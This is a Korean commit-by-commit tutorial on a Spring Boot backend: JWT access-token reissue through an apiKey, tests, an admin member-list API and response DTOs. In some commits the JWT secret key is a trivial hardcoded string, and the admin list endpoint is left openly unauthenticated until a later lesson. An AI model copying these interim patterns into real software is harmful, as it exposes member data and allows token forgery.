### 커밋 078: 유효하지 않은 엑세스 토큰을 apiKey로 재발급하는지 검사하는 테스트 추가 (88강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/test/java/com/back/domain/member/member/controller/ApiV1MemberControllerTest.java` | `t7` 추가. 올바른 apiKey와 잘못된 엑세스 토큰으로 내 정보를 요청하면, 응답 헤더 `Authorization`과 `accessToken` 쿠키에 같은 새 토큰이 실려 오는지 검사 |

구현보다 테스트를 먼저 추가합니다. 이 시점의 `Rq.getActor`는 apiKey로 인증만 하고 새 토큰을 발급하지 않으므로, 응답에 `Authorization` 헤더가 없어 `t7`은 실패합니다. 079에서 구현합니다.

#### 코드 상세 설명

> 줄 번호는 078 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1MemberControllerTest.java`**

```java
 19  import static org.hamcrest.Matchers.blankOrNullString;
 20  import static org.hamcrest.Matchers.not;
...
200      @Test
201      @DisplayName("엑세스 토큰이 만료되었거나 유효하지 않다면 apiKey를 통해서 재발급")
202      void t7() throws Exception {
203          Member actor = memberService.findByUsername("user1").get();
204          String actorApiKey = actor.getApiKey();
205
206          ResultActions resultActions = mvc
207                  .perform(
208                          get("/api/v1/members/me")
209                                  .header("Authorization", "Bearer " + actorApiKey + " wrong-access-token")
210                  )
211                  .andDo(print());
212
213          resultActions
214                  .andExpect(handler().handlerType(ApiV1MemberController.class))
215                  .andExpect(handler().methodName("me"))
216                  .andExpect(status().isOk())
217                  .andExpect(header().string("Authorization", not(blankOrNullString())))
218                  .andExpect(
219                          result -> {
220                              Cookie accessTokenCookie = result.getResponse().getCookie("accessToken");
221                              assertThat(accessTokenCookie.getValue()).isNotBlank();
222                              assertThat(accessTokenCookie.getPath()).isEqualTo("/");
223                              assertThat(accessTokenCookie.isHttpOnly()).isTrue();
224
225                              String headerAuthorization = result.getResponse().getHeader("Authorization");
226                              assertThat(headerAuthorization).isNotBlank();
227
228                              assertThat(headerAuthorization).isEqualTo(accessTokenCookie.getValue());
229                          }
230                  );
231      }
```

- **[203~204]** user1의 **진짜 apiKey**를 꺼냅니다.
- **[209]** `Bearer {apiKey} wrong-access-token`: apiKey는 맞고, 엑세스 토큰 자리에는 서명이 맞을 수 없는 아무 문자열을 넣었습니다. 테스트 이름의 "만료되었거나 유효하지 않다면" 중 "유효하지 않은" 경우입니다. 만료된 토큰도 `payload`가 `null`이 되는 것은 같습니다(76강). `getActor`에서 `payload`가 `null`이 되어 apiKey 경로로 인증됩니다.
- **[208], [215]** 요청 대상은 내 정보 API(`me`)입니다. 재발급은 `getActor` 안에서 일어나므로, `getActor`를 부르는 API라면 어느 것으로 확인해도 됩니다.
- **[216]** apiKey로 인증되므로 요청 자체는 200으로 성공해야 합니다.
- **[217]** `header().string(이름, 매처)`로 **응답 헤더** `Authorization`을 검사합니다. Hamcrest의 `blankOrNullString()`은 "`null`이거나 빈 문자열"이고, `not(...)`으로 뒤집었으므로 "값이 있어야 한다"는 뜻입니다. **[19~20]** 은 이 두 매처의 import입니다.
- **[220~223]** 응답에 `accessToken` 쿠키가 있고, 값이 비어 있지 않으며, 74강의 로그인 쿠키와 같은 속성(`path=/`, `HttpOnly`)인지 확인합니다.
- **[225~228]** 응답 헤더 `Authorization`의 값이 **쿠키 값과 똑같은지** 확인합니다. 새로 발급한 토큰 하나를 쿠키와 헤더 두 곳에 실어 보내라는 요구입니다. 헤더 값에는 `Bearer `가 붙지 않고 토큰 문자열만 들어가야 한다는 뜻이기도 합니다.

**테스트 결과**: `./gradlew test` 32개 중 1개 실패

- 실패: `ApiV1MemberControllerTest > 엑세스 토큰이 만료되었거나 유효하지 않다면 apiKey를 통해서 재발급`

### 커밋 079: 엑세스 토큰이 유효하지 않으면 `getActor`가 새로 발급해 쿠키·헤더로 전달 (88강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/rq/Rq.java` | `getActor`가 엑세스 토큰의 존재·유효 여부를 기억해 두었다가, 왔는데 유효하지 않았으면 새 엑세스 토큰을 만들어 `accessToken` 쿠키와 `Authorization` 응답 헤더에 넣음. 응답 헤더를 쓰는 `setHeader` 추가 |

078의 `t7`을 통과시킵니다. 이제 엑세스 토큰이 만료되거나 위조되어도, apiKey가 맞으면 그 요청은 성공하고 응답에 새 엑세스 토큰이 실려 나갑니다.

#### 코드 상세 설명

> 줄 번호는 079 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `Rq.java`**

```java
 45          Member member = null;
 46          boolean isAccessTokenExists = !accessToken.isBlank();
 47          boolean isAccessTokenValid = false;
 48
 49          if (isAccessTokenExists) {
 50              Map<String, Object> payload = memberService.payload(accessToken);
 51
 52              if (payload != null) {
 53                  int id = (int) payload.get("id");
 54                  String username = (String) payload.get("username");
 55                  String name = (String) payload.get("name");
 56
 57                  member = new Member(id, username, name);
 58
 59                  isAccessTokenValid = true;
 60              }
 61          }
 62
 63          if (member == null) {
 64              member = memberService
 65                      .findByApiKey(apiKey)
 66                      .orElseThrow(() -> new ServiceException("401-3", "API 키가 유효하지 않습니다."));
 67          }
 68
 69          if (isAccessTokenExists && !isAccessTokenValid) {
 70              String actorAccessToken = memberService.genAccessToken(member);
 71
 72              setCookie("accessToken", actorAccessToken);
 73              setHeader("Authorization", actorAccessToken);
 74          }
 75
 76          return member;
 77      }
...
 86      private void setHeader(String name, String value) {
 87          if (value == null) value = "";
 88
 89          if (value.isBlank()) {
 90              resp.setHeader(name, "");
 91          } else {
 92              resp.setHeader(name, value);
 93          }
 94      }
```

- **[46~47]** 엑세스 토큰에 대한 두 가지 사실을 변수로 기억해 둡니다.
  - `isAccessTokenExists`: 요청에 엑세스 토큰이 **왔는지**. 75강의 `if (!accessToken.isBlank())` 조건에 이름을 붙인 것입니다.
  - `isAccessTokenValid`: 그 토큰이 **유효했는지**. 처음에는 `false`이고, 서명 검증에 성공했을 때만 **[59]** 에서 `true`가 됩니다.
  - 이렇게 따로 두는 이유는 **[69]** 에서 "왔는데 유효하지 않았다"를 판단해야 하기 때문입니다. `member == null`만으로는 엑세스 토큰이 아예 없었던 것인지, 있었는데 실패한 것인지 구분할 수 없습니다.
- **[49~61]** 토큰으로 `Member`를 만드는 부분은 076과 같고, 성공 표시 **[59]** 만 더해졌습니다.
- **[63~67]** apiKey로 대체하는 부분은 그대로입니다. apiKey도 틀리면 여기서 `401-3` 예외가 나므로 아래 재발급까지 오지 않습니다. 즉 **새 토큰은 apiKey가 맞을 때만** 발급됩니다. 78강에서 말한 "리프레시 토큰으로 엑세스 토큰을 다시 받는다"가 바로 이 흐름입니다.
- **[69~74]** **재발급.**
  - **[69]** 엑세스 토큰이 **왔는데 유효하지 않았을 때만** 발급합니다. apiKey만 보낸 요청(엑세스 토큰을 쓰지 않는 클라이언트)에는 새 토큰을 만들어 주지 않습니다.
  - **[70]** apiKey로 찾은 회원으로 68강의 `memberService.genAccessToken`을 불러 새 토큰을 만듭니다. 86강 이후이므로 `id`, `username`, `name`이 들어갑니다.
  - **[72]** 74강에서 로그인할 때 쓰던 `setCookie`로 `accessToken` 쿠키를 새 값으로 덮어씁니다. `path=/`, `HttpOnly`도 그대로 붙습니다. 브라우저는 다음 요청부터 새 쿠키를 자동으로 보냅니다.
  - **[73]** 같은 토큰을 응답 헤더 `Authorization`에도 넣습니다. 헤더로 토큰을 보내는 클라이언트(Postman, 88강의 프론트 예시)는 이 값을 읽어 자기 쪽 엑세스 토큰을 교체합니다. 값에는 `Bearer `를 붙이지 않고 토큰만 넣습니다.
- **[86~94]** 응답 헤더를 설정하는 도우미입니다. `HttpServletResponse.setHeader(이름, 값)`은 같은 이름의 헤더가 있으면 덮어씁니다. `setCookie`(`public`)와 달리 `private`이라 `Rq` 안에서만 씁니다.
  - `null`이면 빈 문자열로 바꾼 뒤, 비어 있으면 `""`을, 아니면 그 값을 넣습니다. 결과적으로 두 갈래 모두 `value`를 그대로 넣는 것과 같아서 `if`가 사실상 하는 일은 없습니다. 강의 원본 그대로입니다. `setCookie`의 "값이 비면 삭제" 구조를 본떠 만든 모양입니다.

| 경우 | 요청 | 응답 |
|---|---|---|
| apiKey만 | `Authorization: Bearer {apiKey}` | apiKey로 인증, 재발급 없음 |
| apiKey + 유효한 엑세스 토큰 | `Authorization: Bearer {apiKey} {accessToken}` | 토큰으로 인증, 재발급 없음 |
| apiKey + 만료·위조된 엑세스 토큰 | `Authorization: Bearer {apiKey} {잘못된 토큰}` | apiKey로 인증, 응답 헤더 `Authorization: {새 토큰}`, `Set-Cookie: accessToken={새 토큰}; Path=/; HttpOnly` |
| 틀린 apiKey + 만료·위조된 엑세스 토큰 | `Authorization: Bearer {틀린 apiKey} {잘못된 토큰}` | `401-3` API 키가 유효하지 않습니다. (재발급 없음) |

**테스트 결과**: `./gradlew test` 전체 통과 (32개)

## 89강: 엑세스 토큰이 정말 만료되면 재발급되는지 확인

88강의 `t7`은 "위조된" 엑세스 토큰으로 재발급을 확인했습니다. 이 강에서는 **실제로 만료된** 토큰에서도 재발급이 되는지 눈으로 확인합니다. 만료 시간이 20분이면 기다리기 어려우므로, 엑세스 토큰의 만료 시간을 잠깐 **10초**로 줄였다가 확인이 끝나면 다시 20분으로 되돌립니다.

확인 흐름은 이렇습니다(88강의 Postman 설정 기준).

1. 로그인해서 apiKey와 엑세스 토큰을 받습니다. Postman 컬렉션 변수에 둘 다 저장됩니다(75강).
2. 10초 안에 인증이 필요한 요청을 보냅니다. 엑세스 토큰이 유효하므로 응답 헤더에 `Authorization`이 없습니다.
3. 10초가 지난 뒤 다시 요청합니다. 엑세스 토큰이 만료되어 `payload`가 `null`이 되고, apiKey로 인증된 뒤 응답 헤더 `Authorization`에 새 토큰이 실려 옵니다. Post Response Script가 컬렉션 변수 `accessToken`을 교체합니다.
4. 바로 다시 요청하면 새 토큰으로 인증되므로 응답 헤더 `Authorization`이 다시 없습니다.

커밋은 두 개입니다. 080에서 만료 시간을 10초로 줄이고, 081에서 20분으로 되돌립니다. 결과적으로 코드는 88강과 같아집니다.

### 커밋 080: 확인용으로 엑세스 토큰 만료 시간을 10초로 줄임 (89강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/resources/application.yaml` | `custom.accessToken.expirationSeconds`를 `#{60*20}`(20분)에서 `#{10}`(10초)으로 변경 |

엑세스 토큰이 발급 10초 뒤에 만료됩니다. 88강의 재발급이 실제 만료에서도 동작하는지 빨리 확인하기 위한 임시 설정입니다.

#### 코드 상세 설명

> 줄 번호는 080 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `application.yaml`**

```yaml
28  custom:
29    jwt:
30      secretKey: abcdefghijklmnopqrstuvwxyz0123456789abcdefghijklmnopqrstuvwxyz0123456789abcdefghijklmnopqrstuvwxyz0123456789
31    accessToken:
32      expirationSeconds: "#{10}"
```

- **[32]** 73강에서 만든 설정입니다. 값은 여전히 SpEL 식이고 `#{10}`은 그냥 `10`(초)입니다. `AuthTokenService`가 `@Value("${custom.accessToken.expirationSeconds}")`로 이 값을 받아 `genAccessToken`에서 쓰므로, 코드 변경 없이 설정 한 줄로 만료 시간이 바뀝니다. 73강에서 이 값을 설정 파일로 뺀 덕분입니다.

**테스트 결과**: `./gradlew test` 전체 통과 (32개)

### 커밋 081: 엑세스 토큰 만료 시간을 다시 20분으로 (89강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/resources/application.yaml` | `custom.accessToken.expirationSeconds`를 `#{10}`에서 다시 `#{60*20}`으로 변경 |

080에서 10초로 줄였던 만료 시간을 원래의 20분으로 되돌립니다. 이 커밋 이후의 코드는 079(88강)와 같습니다.

#### 코드 상세 설명

> 줄 번호는 081 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `application.yaml`**

```yaml
31    accessToken:
32      expirationSeconds: "#{60*20}"
```

- **[32]** 73강의 값 그대로입니다. `60*20` = 1200초, 즉 20분입니다. 77강에서 본 것처럼 엑세스 토큰은 폐기할 수 없으므로 수명을 짧게 두되, 너무 짧으면 88강의 재발급이 자주 일어나 apiKey 경로(DB 조회)를 그만큼 자주 타게 됩니다.

**테스트 결과**: `./gradlew test` 전체 통과 (32개)

# 4부: 스프링 시큐리티 (90강~)

## 90강: 관리자용 회원 다건조회 API

스프링 시큐리티를 붙이기 전에, 지금 방식으로 인증·인가를 직접 짜면 얼마나 번거로운지 먼저 겪어 봅니다. 그 재료로 **관리자만 써야 하는 API**를 만듭니다. 첫 번째가 회원 목록을 내려 주는 `GET /api/v1/adm/members`입니다. 주소에 `adm`을 넣어 관리자용 API를 일반 API(`/api/v1/members`)와 구분하고, 컨트롤러도 `ApiV1AdmMemberController`로 따로 둡니다.

이번 강에서는 목록 조회 자체만 만들고, "관리자만"이라는 제한은 아직 넣지 않습니다(93강에서 넣습니다). 강의 노트는 그 제한을 넣고 나면 컨트롤러가 어떤 모양이 되는지 미리 보여 줍니다. 엔드포인트마다 맨 앞에 `rq.getActor()`로 **인증**하고, `actor.isAdmin()`이 아니면 `403-1`을 던지는 **인가** 코드가 똑같이 반복됩니다. 스프링 시큐리티가 없으면 관리자용 컨트롤러의 모든 엔드포인트마다 이 체크를 직접 넣어야 한다는 것이 이 강의 문제 제기입니다. (노트의 코드는 설명용 예시입니다. 실제 커밋에서는 메시지가 `권한이 없습니다.`이고, 노트에 나오는 `/secureTip` 엔드포인트는 만들지 않습니다.)

**스프링 시큐리티에서 말하는 인증·인가·로그인.** 27강에서 인증과 인가를 구분했는데, 스프링 시큐리티는 이 말을 조금 더 좁게 씁니다.

| 용어 | 스프링 시큐리티의 정의 | 한 줄로 |
|---|---|---|
| 인증 | 매 요청마다 요청에 담긴 인증정보가 유효한지 확인하고, 그 인증정보로 요청을 보낸 사람이 누구인지 알아내는 것 | "이 요청을 보낸 너는 누구니?" |
| 인가 | 매 요청마다 인증이 끝난 뒤, 그 사용자가 지금 URL(API 엔드포인트)에 접근할 권한이 있는지 확인하는 것 | "네가 누구인지는 알겠는데, 네 권한으로 원하는 목적지(액션 메서드)에 갈 수 있는지 볼게" |
| 로그인 | 클라이언트가 자기 username·password를 서버에 보내고 인증정보를 응답으로 받는 것 | 인증과는 아예 다른 일 |

- 글 수정 때 요청한 사람이 작성자인지 확인하는 것(27강)도 넓게 보면 인가입니다. 하지만 **스프링 시큐리티의 인가는 오직 페이지(API 엔드포인트) 접근 권한 체크만** 뜻합니다. 그래서 스프링 시큐리티의 인가만으로 모든 인가를 처리할 수는 없습니다.
- 로그인은 인증정보를 **받는** 한 번의 행위이고, 인증은 그 인증정보를 들고 온 **매 요청**마다 하는 확인입니다.

90강은 커밋 세 개입니다. 다건조회를 `MemberDto`로 먼저 구현하고(082), 응답에 `username`을 더한 `MemberWithUsernameDto`로 바꾼 뒤(083), 뒤늦게 테스트를 추가합니다(084).

### 커밋 082: 관리자용 회원 다건조회 `GET /api/v1/adm/members` 구현 (90강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/member/member/controller/ApiV1AdmMemberController.java` | 새 파일. 관리자용 회원 컨트롤러와 다건조회 메서드 `getItems` |
| `src/main/java/com/back/domain/member/member/service/MemberService.java` | 회원 전체를 가져오는 `findAll` 추가 |

`GET /api/v1/adm/members`로 모든 회원을 `MemberDto` 배열로 받을 수 있습니다. 아직 인증·인가 체크가 없어서, 지금은 로그인하지 않은 사람도 이 목록을 볼 수 있습니다. 테스트 없이 구현부터 한 커밋이고, 테스트는 084에서 추가합니다.

#### 코드 상세 설명

> 줄 번호는 082 커밋(원본 태그 090) 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1AdmMemberController.java`**

```java
17  @RestController
18  @RequestMapping("/api/v1/adm/members")
19  @RequiredArgsConstructor
20  @Tag(name = "ApiV1AdmMemberController", description = "관리자용 API 회원 컨트롤러")
21  @SecurityRequirement(name = "bearerAuth")
22  public class ApiV1AdmMemberController {
23      private final MemberService memberService;
24
25      @GetMapping
26      @Transactional(readOnly = true)
27      public List<MemberDto> getItems() {
28          List<Member> members = memberService.findAll();
29
30          return members.stream()
31                  .map(MemberDto::new)
32                  .toList();
33      }
34  }
```

- **[18]** 관리자용 API는 주소 가운데에 `adm`을 넣습니다. 일반 회원 API(`/api/v1/members`)와 주소만 봐도 구분되고, 컨트롤러도 따로 둡니다.
- **[20]** OpenAPI 문서(Swagger UI)에서 이 컨트롤러의 API를 묶어 보여 줄 이름과 설명입니다.
- **[21]** 57강에서 각 컨트롤러에 붙인 것과 같습니다. 문서 화면에서 이 API를 호출할 때 `bearerAuth`로 넣은 인증정보가 함께 실립니다.
- **[25]** 주소를 적지 않았으므로 클래스 주소 그대로 `GET /api/v1/adm/members`입니다.
- **[26]** 조회만 하므로 `readOnly = true` 트랜잭션입니다.
- **[27]** 반환 타입이 `RsData`가 아니라 **`List<MemberDto>`** 입니다. 글 다건조회(`List<PostDto> getItems()`)와 같은 방식으로, 응답 본문은 `resultCode`·`msg` 없이 JSON 배열 그대로입니다. `ResponseAspect`는 `RsData`를 돌려주는 메서드에만 걸리므로 여기서는 동작하지 않고, 예외가 없으면 기본값인 200이 나갑니다.
- **[30~32]** 회원 엔티티 목록을 스트림으로 바꿔 하나씩 `MemberDto`로 변환하고(`map`), 다시 리스트로 모읍니다(`toList`). `MemberDto::new`는 `member -> new MemberDto(member)`를 줄여 쓴 **생성자 참조**입니다. 엔티티를 그대로 내보내지 않으므로 비밀번호·`apiKey`는 응답에 실리지 않습니다(18강).

**② `MemberService.java`**

```java
 9  import java.util.List;
...
54      public List<Member> findAll() {
55          return memberRepository.findAll();
56      }
```

- **[54~56]** `findAll`은 `MemberRepository`에 따로 선언하지 않아도 `JpaRepository`가 기본으로 제공하는 메서드입니다. 컨트롤러가 리포지터리를 직접 부르지 않고 서비스를 거치도록 같은 이름의 메서드를 하나 둡니다.

| 경우 | 요청 | 응답 |
|---|---|---|
| 누구나 | `GET /api/v1/adm/members` (인증정보 없어도 됨) | 200, `[{"id":1,"createDate":"...","modifyDate":"...","name":"시스템"}, ...]` |

**테스트 결과**: `./gradlew test` 전체 통과 (32개)

### 커밋 083: `username`을 더한 `MemberWithUsernameDto` 추가 (90강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/member/member/dto/MemberWithUsernameDto.java` | 새 파일. `MemberDto`의 네 항목에 `username`을 더한 DTO |
| `src/main/java/com/back/domain/member/member/controller/ApiV1AdmMemberController.java` | `getItems`가 `MemberWithUsernameDto` 목록을 돌려주도록 변경 |

관리자 화면에서는 회원의 로그인 아이디(`username`)도 보여야 하므로, 다건조회 응답 항목에 `username`을 추가합니다.

#### 코드 상세 설명

> 줄 번호는 083 커밋(원본 태그 090-2) 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `MemberWithUsernameDto.java`**

```java
 7  public record MemberWithUsernameDto(
 8          int id,
 9          LocalDateTime createDate,
10          LocalDateTime modifyDate,
11          String username,
12          String name
13  ) {
14      public MemberWithUsernameDto(Member member) {
15          this(
16                  member.getId(),
17                  member.getCreateDate(),
18                  member.getModifyDate(),
19                  member.getUsername(),
20                  member.getName()
21          );
22      }
23  }
```

- **[7~13]** 18강의 `MemberDto`와 같은 모양의 `record`에 `username` 하나만 더했습니다.
- **[11]** `MemberDto`는 고치지 않고 새 DTO를 만듭니다. `MemberDto`는 회원가입·로그인·내 정보 응답에서 이미 쓰고 있으므로, `username`이 필요한 응답에서만 `MemberWithUsernameDto`를 씁니다. 이름도 "username이 들어 있는 회원 DTO"라는 뜻을 그대로 담았습니다.
- **[14~22]** `Member`를 받아 필요한 값만 꺼내 기본 생성자로 넘기는 생성자입니다. `MemberWithUsernameDto::new`로 쓸 수 있습니다.

**② `ApiV1AdmMemberController.java`**

```java
 4  import com.back.domain.member.member.dto.MemberWithUsernameDto;
...
25      @GetMapping
26      @Transactional(readOnly = true)
27      public List<MemberWithUsernameDto> getItems() {
28          List<Member> members = memberService.findAll();
29
30          return members.stream()
31                  .map(MemberWithUsernameDto::new)
32                  .toList();
33      }
```

- **[27]**, **[31]** 반환 타입과 변환에 쓰는 DTO만 `MemberWithUsernameDto`로 바뀌었습니다. 나머지는 082와 같습니다.

| 경우 | 요청 | 응답 |
|---|---|---|
| 누구나 | `GET /api/v1/adm/members` | 200, `[{"id":1,"createDate":"...","modifyDate":"...","username":"system","name":"시스템"}, ...]` |

**테스트 결과**: `./gradlew test` 전체 통과 (32개)

### 커밋 084: 관리자용 회원 다건조회 테스트 추가 (90강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/test/java/com/back/domain/member/member/controller/ApiV1AdmMemberControllerTest.java` | 새 파일. 다건조회 테스트 `t1` |

18강부터는 테스트를 먼저 쓰고 구현했지만, 이번에는 구현(082·083)을 먼저 했습니다. 강의 커밋 메시지대로 **이런 식으로 구현을 먼저 했다면 뒤늦게라도 테스트를 추가해야 합니다.** 구현이 이미 있으므로 이 테스트는 추가하자마자 통과해야 하는 테스트입니다.

#### 코드 상세 설명

> 줄 번호는 084 커밋(원본 태그 090-3) 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1AdmMemberControllerTest.java`**

```java
22  @ActiveProfiles("test")
23  @SpringBootTest
24  @AutoConfigureMockMvc
25  @Transactional
26  public class ApiV1AdmMemberControllerTest {
27      @Autowired
28      private MemberService memberService;
29      @Autowired
30      private MockMvc mvc;
31
32      @Test
33      @DisplayName("다건조회")
34      void t1() throws Exception {
35          ResultActions resultActions = mvc
36                  .perform(
37                          get("/api/v1/adm/members")
38                  )
39                  .andDo(print());
40
41          List<Member> members = memberService.findAll();
42
43          resultActions
44                  .andExpect(handler().handlerType(ApiV1AdmMemberController.class))
45                  .andExpect(handler().methodName("getItems"))
46                  .andExpect(status().isOk())
47                  .andExpect(jsonPath("$.length()").value(members.size()));
48
49          for (int i = 0; i < members.size(); i++) {
50              Member member = members.get(i);
51              resultActions
52                      .andExpect(jsonPath("$[%d].id".formatted(i)).value(member.getId()))
53                      .andExpect(jsonPath("$[%d].createDate".formatted(i)).value(Matchers.startsWith(member.getCreateDate().toString().substring(0, 20))))
54                      .andExpect(jsonPath("$[%d].modifyDate".formatted(i)).value(Matchers.startsWith(member.getModifyDate().toString().substring(0, 20))))
55                      .andExpect(jsonPath("$[%d].name".formatted(i)).value(member.getName()))
56                      .andExpect(jsonPath("$[%d].username".formatted(i)).value(member.getUsername()));
57          }
58      }
59  }
```

- **[22~25]** 다른 컨트롤러 테스트와 같은 설정입니다. `test` 프로필로 스프링 앱 전체를 띄우고, `MockMvc`로 가짜 HTTP 요청을 보내며, 테스트가 끝나면 DB 변경을 롤백합니다.
- **[37]** 인증정보 없이 요청합니다. 지금 `getItems`에는 인증·인가 체크가 없으므로 이대로 200이 나옵니다. 93강에서 관리자 체크를 넣을 때 이 요청에 관리자의 apiKey를 붙입니다.
- **[41]** 기대값을 만들려고 테스트 안에서 직접 회원 전체를 조회합니다. 컨트롤러와 같은 `findAll`이므로 순서도 같습니다.
- **[47]** 응답이 `RsData`가 아니라 JSON 배열이므로 경로가 `$`(최상위)부터 시작합니다. `$.length()`는 배열의 길이, 즉 회원 수입니다.
- **[49~57]** 배열의 각 원소(`$[0]`, `$[1]`, ...)를 같은 순서의 회원과 하나씩 비교합니다. `"$[%d].id".formatted(i)`는 `%d` 자리에 `i`를 넣어 `$[0].id` 같은 경로를 만듭니다.
  - **[53~54]** 날짜는 앞 20글자만 비교합니다. 18강의 회원가입 테스트에서 쓴 방식 그대로입니다.
  - **[56]** 083에서 추가한 `username`까지 확인합니다.

**테스트 결과**: `./gradlew test` 전체 통과 (33개)

## 91강: 내 정보 API 응답을 간소화하고 `username` 추가

40강에서 만든 내 정보 API(`GET /api/v1/members/me`)는 지금까지 `RsData`로 감싼 응답(`resultCode`, `msg`, `data`)을 돌려줬습니다. 90강의 관리자용 회원 조회처럼, 이 API도 **회원 정보 자체만** 돌려주도록 양식을 간소화합니다. 그리고 90강에서 만든 `MemberWithUsernameDto`를 써서 응답에 `username`을 추가합니다. 내 정보는 본인만 보는 정보이므로 로그인 아이디가 들어가도 됩니다.

| | 40강~90강 | 91강 |
|---|---|---|
| 응답 본문 | `{"resultCode":"200-1","msg":"유저1님의 정보입니다.","data":{"id":...,"createDate":...,"modifyDate":...,"name":"유저1"}}` | `{"id":...,"createDate":...,"modifyDate":...,"username":"user1","name":"유저1"}` |
| 반환 타입 | `RsData<MemberDto>` | `MemberWithUsernameDto` |

회원을 DB에서 다시 조회하는 부분(87강)은 그대로입니다. 테스트를 먼저 새 양식으로 바꾸고(085), 구현합니다(086).

### 커밋 085: 내 정보 테스트를 간소화된 응답 양식으로 변경 (91강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/test/java/com/back/domain/member/member/controller/ApiV1MemberControllerTest.java` | 내 정보 테스트 `t3`(헤더), `t4`(쿠키)의 기대값을 `RsData` 양식에서 회원 정보만 있는 양식으로 바꾸고 `username` 검사 추가 |

**이 커밋에서 `t3`, `t4`는 실패하는 것이 정상입니다.** 컨트롤러는 아직 `resultCode`·`msg`·`data`로 감싼 응답을 돌려주므로, 최상위에서 `$.id`, `$.username`을 찾을 수 없습니다. 다음 커밋(086)에서 구현을 바꿉니다.

#### 코드 상세 설명

> 줄 번호는 085 커밋(원본 태그 091) 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1MemberControllerTest.java`**

```java
114     @Test
115     @DisplayName("내 정보")
116     void t3() throws Exception {
...
129         resultActions
130                 .andExpect(handler().handlerType(ApiV1MemberController.class))
131                 .andExpect(handler().methodName("me"))
132                 .andExpect(status().isOk())
133                 .andExpect(jsonPath("$.id").value(member.getId()))
134                 .andExpect(jsonPath("$.createDate").value(Matchers.startsWith(member.getCreateDate().toString().substring(0, 20))))
135                 .andExpect(jsonPath("$.modifyDate").value(Matchers.startsWith(member.getModifyDate().toString().substring(0, 20))))
136                 .andExpect(jsonPath("$.username").value(member.getUsername()))
137                 .andExpect(jsonPath("$.name").value(member.getName()));
138     }
...
140     @Test
141     @DisplayName("내 정보, with apiKey Cookie")
142     void t4() throws Exception {
...
155         resultActions
156                 .andExpect(handler().handlerType(ApiV1MemberController.class))
157                 .andExpect(handler().methodName("me"))
158                 .andExpect(status().isOk())
159                 .andExpect(jsonPath("$.id").value(member.getId()))
160                 .andExpect(jsonPath("$.createDate").value(Matchers.startsWith(member.getCreateDate().toString().substring(0, 20))))
161                 .andExpect(jsonPath("$.modifyDate").value(Matchers.startsWith(member.getModifyDate().toString().substring(0, 20))))
162                 .andExpect(jsonPath("$.username").value(member.getUsername()))
163                 .andExpect(jsonPath("$.name").value(member.getName()));
164     }
```

- 요청 부분(헤더로 apiKey를 보내는 `t3`, 쿠키로 보내는 `t4`)은 그대로이고, 응답 검사만 바뀌었습니다.
- 지워진 검사: `$.resultCode`(`200-1`), `$.msg`(`...님의 정보입니다.`), `$.data`가 있는지. 응답이 더 이상 `RsData`가 아니기 때문입니다.
- **[133~135]**, **[137]**, **[159~161]**, **[163]** 예전에는 `$.data.id`처럼 `data` 아래를 보던 경로가 `$.id`처럼 최상위로 올라왔습니다.
- **[136]**, **[162]** 새로 `username`을 확인합니다.
- `status().isOk()`는 그대로입니다. `RsData`가 없어도 예외가 없으면 기본 200이 나갑니다.

**테스트 결과**: `./gradlew test` 33개 중 2개 실패

- 실패: `ApiV1MemberControllerTest > 내 정보`
- 실패: `ApiV1MemberControllerTest > 내 정보, with apiKey Cookie`

### 커밋 086: 내 정보 API가 `MemberWithUsernameDto`를 그대로 반환 (91강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/member/member/controller/ApiV1MemberController.java` | `me`의 반환 타입을 `RsData<MemberDto>`에서 `MemberWithUsernameDto`로 바꾸고 `RsData` 생성 코드 삭제 |

085에서 바꾼 내 정보 테스트를 통과시키는 구현입니다.

#### 코드 상세 설명

> 줄 번호는 086 커밋(원본 태그 091-2) 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1MemberController.java`**

```java
 5  import com.back.domain.member.member.dto.MemberWithUsernameDto;
...
119     @GetMapping("/me")
120     @Transactional(readOnly = true)
121     public MemberWithUsernameDto me() {
122         Member actor = memberService.findById(rq.getActor().getId()).get();
123
124         return new MemberWithUsernameDto(actor);
125     }
```

- **[121]** 반환 타입이 DTO 자체입니다. 스프링 MVC가 이 객체를 그대로 JSON으로 바꿔 응답 본문에 씁니다. `RsData`를 돌려주지 않으므로 `ResponseAspect`도 걸리지 않고, 정상 응답이면 200입니다.
- **[122]** 그대로입니다. `rq.getActor()`가 엑세스 토큰으로 만든 회원 객체에는 `createDate` 같은 값이 없고, 내 정보는 최신 값이어야 하므로 `id`로 DB에서 다시 조회합니다(87강).
- **[124]** 예전의 `new RsData<>("200-1", "%s님의 정보입니다.", new MemberDto(actor))` 대신 `MemberWithUsernameDto` 하나만 돌려줍니다.
